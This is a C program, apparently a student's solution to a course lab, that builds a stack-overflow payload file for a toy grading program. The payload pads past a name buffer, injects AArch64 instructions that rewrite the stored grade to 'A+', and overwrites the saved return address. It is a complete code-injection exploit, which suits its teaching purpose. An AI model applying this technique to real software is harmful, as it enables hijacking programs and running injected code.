/*--------------------------------------------------------------------*/
/* createdataAplus.c                                                  */
/* Authors: Vikram Kakaria, Saurish Srivastava                        */
/*--------------------------------------------------------------------*/

/* Produces a file called dataAplus with the student name, a nullbyte,
padding to overrun the stack, and the address of the instruction
in main to get an A+, the latter of which will overwrite getName's
stored x30. */

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include "miniassembler.h"

/* The main function writes all the bytes for the exploit into
   dataAplus. It takes no arguments, reads no input, writes only
   to the file "dataAplus", and returns EXIT_SUCCESS on success,
   or EXIT_FAILURE if the file cannot be opened. */
int main(void)
{
    FILE *file;
    unsigned long ulNewReturn;
    unsigned int uiInstrLoadA;
    unsigned int uiInstrCallPrint;
    unsigned int uiInstrMovPlus;
    unsigned int uiInstrAdrGrade;
    unsigned int uiInstrStorePlus;
    unsigned int uiInstrBranchBack;

    /* Create file named "dataAplus" in "wb" mode */
    file = fopen("dataAplus", "wb");
    if (file == NULL)
        return EXIT_FAILURE;

    /* 9-byte name (we shrunk it for challenge) + nullbyte */
    fprintf(file, "VikramSau");
    fprintf(file, "%c", '\0');

    /* Write 10 byte padding */
    fprintf(file, "VSVSVSVSVS");

    /* Write the character 'A' */
    fputc('A', file);

    /* Write 3 alignment null-bytes */
    fprintf(file, "%c", '\0');
    fprintf(file, "%c", '\0');
    fprintf(file, "%c", '\0');

    /* Write the injected instructions */
    /* adr x0, 0x42006c (address of 'A') */
    uiInstrLoadA = MiniAssembler_adr(0, 0x42006c, 0x420070);
    fwrite(&uiInstrLoadA, sizeof(unsigned int), 1, file);

    /* bl 0x400690 (printf) */
    uiInstrCallPrint = MiniAssembler_bl(0x400690, 0x420074);
    fwrite(&uiInstrCallPrint, sizeof(unsigned int), 1, file);

    /* mov w0, #'+' */
    uiInstrMovPlus = MiniAssembler_mov(0, '+');
    fwrite(&uiInstrMovPlus, sizeof(unsigned int), 1, file);

    /* adr x1, 0x420044 (address of grade) */
    uiInstrAdrGrade = MiniAssembler_adr(1, 0x420044, 0x42007c);
    fwrite(&uiInstrAdrGrade, sizeof(unsigned int), 1, file);

    /* strb w0, [x1] */
    uiInstrStorePlus = MiniAssembler_strb(0, 1);
    fwrite(&uiInstrStorePlus, sizeof(unsigned int), 1, file);

    /* b 0x40089c (branch back) */
    uiInstrBranchBack = MiniAssembler_b(0x40089c, 0x420084);
    fwrite(&uiInstrBranchBack, sizeof(unsigned int), 1, file);

    /* Write the new return address */
    ulNewReturn = 0x420070;
    fwrite(&ulNewReturn, sizeof(unsigned long), 1, file);

    /* Close the file and return success */
    fclose(file);
    return EXIT_SUCCESS;
}